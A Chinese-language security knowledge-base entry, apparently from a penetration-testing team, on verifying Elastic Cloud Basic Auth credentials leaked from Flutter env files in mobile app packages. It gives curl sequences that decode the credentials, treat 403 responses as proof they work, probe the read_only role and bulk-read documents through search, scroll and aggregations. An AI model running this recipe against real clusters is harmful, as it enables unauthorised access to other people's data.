# 泄露的 Elastic Basic Auth 凭据有效性验证与 read_only 文档读取边界

> 来源形态：移动端安装包（IPA/APK）Flutter `assets/env/*.env` 里的
> `*_ANALYSIS_AUTH` / `ELASTICPRESS_BASIC_AUTH`（base64 `user:pass`），
> 指向一台 Elastic Cloud 生产集群（`<deployment>.es.<region>.aws.found.io:9243`）。
> 本条只讲**拿到凭据之后怎么证明它有效、能读到什么、读不到什么**。
> 凭据来源侧见 kb `s3-anon-ipa-download-flutter-env-plaintext-secrets`（id 1552）。
> 脱敏说明：口令与 base64 一律写作 `<REDACTED>`，只保留用户名形态与结构。

## 0. 目标形态与前置

- 端点：`https://<deployment>.es.<region>.aws.found.io:9243`（Elastic Cloud，**https**）
- 认证：HTTP Basic（X-Pack Security，`native` realm）
- 索引：ElasticPress 典型命名 `<site>-post-1` / `<site>-term-1`，常同时存在
  `reindexed-v8-...` 前缀的 reindex 副本与 `...hml...`（homolog）索引
- 凭据取得：`echo '<B64>' | base64 -d` → `<user>.<env>:<口令>`

前置只有两条：**能直连该 host（本机有代理/fake-ip 时 `curl --noproxy '*'`）**、
**env 里的 base64 能解出 user:pass**。零会话、零 Cookie。

## 1. 阴性对照（必做）

```bash
curl -sk --noproxy '*' -D - "https://<ES_HOST>:9243/" -o -
```

实测：

```
HTTP/2 401
{"error":{"type":"security_exception","reason":"missing authentication credentials for REST request [/]"},"status":401}
```

目的：确认集群确实开了安全（不是匿名可读），后面带凭据的响应才有对照意义。

## 2. 有效性判定：403 才是好消息

```bash
curl -sk --noproxy '*' -u '<user>:<口令>' -D - "https://<ES_HOST>:9243/" -o -
```

实测：

```
HTTP/2 403
{"error":{"reason":"action [cluster:monitor/main] is unauthorized for user [<user>] with effective roles [read_only]"},"status":403}
```

**判据（本条核心）**

| 响应 | 含义 |
|---|---|
| `403` + `is unauthorized for user [X] with effective roles [...]` | 服务端**认得** X ⇒ 凭据有效，且顺手拿到角色上限 |
| `401` + `unable to authenticate user` / `invalid credentials` | 凭据无效/过期/禁用 |

很多人看到 `403` 就认为认证失败并放弃 —— 这是本类目标最常见的漏报。
Elastic 的语义是：认证层先过，再判授权；403 说明认证层已经过了。

## 3. 身份落定

```bash
curl -sk --noproxy '*' -u '<user>:<口令>' "https://<ES_HOST>:9243/_security/_authenticate"
```

实测：

```
HTTP/2 200
{"username":"<user>","roles":["read_only"],"full_name":"...",
 "authentication_realm":{"name":"native","type":"native"},"authentication_type":"realm"}
```

该端点被角色禁用时返回 401，**不要**据此推翻第 2 步的结论。

## 4. 能力探边（read_only 的典型梯度）

```bash
for p in / /_cluster/health /_cat/indices?v /_mapping; do
  printf '%-24s' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' -u '<user>:<口令>' "https://<ES_HOST>:9243$p"
done
```

实测：`/` 403、`/_cluster/health` 403、`/_cat/indices` 403
（`action [indices:monitor/settings/get] is unauthorized for user [...] with effective roles [read_only]`）、
`/_mapping` 403 —— **元数据面全关，数据面另说**。

所以**不能用 `_cat/indices` 判断「读不到数据」**，必须回到 `_search`。

## 5. 数据面验证（有回显才算）

```bash
curl -sk --noproxy '*' -u '<user>:<口令>' \
  -H 'Content-Type: application/json' -X POST "https://<ES_HOST>:9243/_search" \
  -d '{"size":3,"_source":true}'
```

实测 `HTTP/2 200`（29,423B），关键回显结构：

```json
{"_shards":{"total":69,"successful":69},
 "hits":{"total":{"value":10000,"relation":"gte"},
 "hits":[{"_index":"<site>-post-1",
          "_source":{"post_author":{"login":"<internal-author>","display_name":"...","id":71},
                     "post_title":"...","post_content":"...","post_status":"publish",
                     "meta":{"coAutores":["..."]}}}]}}
```

要点：
- `hits.total.relation == "gte"` + `value == 10000` 是 `track_total_hits` 默认上限，
  **不是**只有 1 万条；
- `post_author.login` 是内部账号名（比 display_name 更有横向价值）；
- `post_status` 可能是 `draft`，即草稿也在索引里。

## 6. 可读范围清点

```bash
curl -sk --noproxy '*' -u '<user>:<口令>' \
  -H 'Content-Type: application/json' -X POST "https://<ES_HOST>:9243/_search" \
  -d '{"size":0,"aggs":{"idx":{"terms":{"field":"_index","size":300}}}}'
```

实测（5 个索引，合计约 13.7 万文档）：

```json
{"aggregations":{"idx":{"buckets":[
  {"key":"<site>-post-1","doc_count":72571},
  {"key":"reindexed-v8-<site>-post-1","doc_count":62277},
  {"key":"reindexed-v8-<site>-hml-post-1","doc_count":1073},
  {"key":"<site>-term-1","doc_count":463},
  {"key":"reindexed-v8-<site>-term-1","doc_count":469}]}}}
```

这一步同时完成三件事：证明数据面可读、给出索引清单、给出规模（用于定级）。

## 7. 按 ID 直读与翻页

```bash
curl -sk --noproxy '*' -u '<user>:<口令>' "https://<ES_HOST>:9243/<index>/_doc/<id>"
# 200 / 9,725B，_source 完整（含 ID、post_type、post_status、post_author、meta.coAutores）
```

批量取数：
- `search_after`：`{"size":500,"sort":[{"post_date":"asc"}],"search_after":[...]}`
- 或 `scroll`：`POST /<index>/_search?scroll=2m` → `POST /_search/scroll`
- 单次 `size` ≤500、间隔 ≥1s，避开 `max_result_window`(10000) 与 429/circuit breaker。

## 8. 判据速查 / 失败原因

| 现象 | 结论 / 处置 |
|---|---|
| 无凭据 401 missing authentication credentials | 集群开了安全，正常基线 |
| 带凭据 403 `is unauthorized for user [X] ... roles [...]` | **凭据有效**（不是失败），roles 即权限上限 |
| 带凭据 401 `unable to authenticate user` | 凭据错/过期/被禁用 |
| `/_search` 200 但 0 hit | 索引名/别名受限；换 `match_all` + `_index` 聚合复核 |
| 403 `no permissions for [indices:data/read/search]` | 角色无读权限，到此为止 |
| `/_cat/*`、`/_mapping` 403 但 `_search` 200 | read_only 的典型形态，属正常 |
| 200 但正文是 HTML / 代理错误页 | 没加 `--noproxy '*'`，或前置中间盒改写 → 假阳性 |
| TLS 握手失败 / reset | 换了 http，或需要直连出口（该 host 常过不了平台代理） |
| 口令含 `#` `!` 被截断 | shell 用单引号包裹，或改用 `-H 'Authorization: Basic <b64>'` |

## 9. 定级与合规

- 数据以**已发布文章 + 站内作者信息**为主，抽样未见客户 PII ⇒ medium；
  若索引里出现用户表、工单、邮箱/手机号，再上调。
- read_only 角色写面（`_bulk`、`_delete_by_query`、`_snapshot`）应全部 403，
  确认后**不要**尝试绕过或写入。
- 报告里只统计条数与字段形态、抽样脱敏；不回传全量正文。
- 凭据来源若为第三方白标平台的安装包，定性为「白标平台侧生产凭据泄露」，
  不要把平台侧问题写成被评估客户自身的问题。